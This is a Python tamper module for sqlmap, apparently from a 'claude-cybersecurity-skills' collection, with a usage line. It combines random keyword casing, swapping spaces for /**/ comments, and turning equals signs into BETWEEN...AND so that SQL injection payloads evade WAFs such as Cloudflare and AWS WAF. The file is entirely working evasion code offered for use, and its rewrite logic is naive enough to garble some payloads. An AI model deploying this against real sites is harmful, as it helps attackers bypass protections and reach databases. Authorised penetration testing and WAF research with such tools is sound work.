#!/usr/bin/env python
# claude-cybersecurity-skills sqlmap tamper: random case + space-to-/**/ + between bypass
# Combines 3 common bypass techniques in one tamper for WAFs like Cloudflare/AWS WAF
# Usage: sqlmap -u URL --tamper=ccs_random_case_between

import random
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL

KEYWORDS = (
    "SELECT", "UNION", "FROM", "WHERE", "AND", "OR", "ORDER", "BY",
    "GROUP", "HAVING", "LIMIT", "OFFSET", "INSERT", "INTO", "VALUES",
    "UPDATE", "SET", "DELETE", "JOIN", "INNER", "OUTER", "LEFT", "RIGHT",
    "EXISTS", "CASE", "WHEN", "THEN", "ELSE", "END", "AS", "ON", "IS",
    "NULL", "TRUE", "FALSE", "LIKE", "BETWEEN", "IN", "ANY", "ALL",
    "DISTINCT", "SCHEMA", "DATABASE", "TABLE", "COLUMN", "USER", "CURRENT_USER"
)


def dependencies():
    pass


def random_case(word):
    """ABC -> aBc, AbC, etc."""
    return ''.join(c.upper() if random.choice([True, False]) else c.lower() for c in word)


def tamper(payload, **kwargs):
    """
    Replaces equal signs with BETWEEN ... AND ..., randomizes case,
    and replaces spaces with /**/.
    """
    if payload:
        # Random-case keywords
        for kw in KEYWORDS:
            if kw in payload.upper():
                payload = payload.replace(kw, random_case(kw))
                payload = payload.replace(kw.lower(), random_case(kw))

        # Spaces to /**/
        payload = payload.replace(' ', '/**/')

        # Equals to BETWEEN+AND
        # (only top-level — naive split, may need tuning for nested)
        if '=' in payload:
            parts = payload.split('=')
            new = parts[0]
            for i, p in enumerate(parts[1:], start=1):
                new += '/**/' + random_case('BETWEEN') + '/**/' + p.strip() + '/**/' + random_case('AND') + '/**/' + p.strip()
            payload = new

    return payload
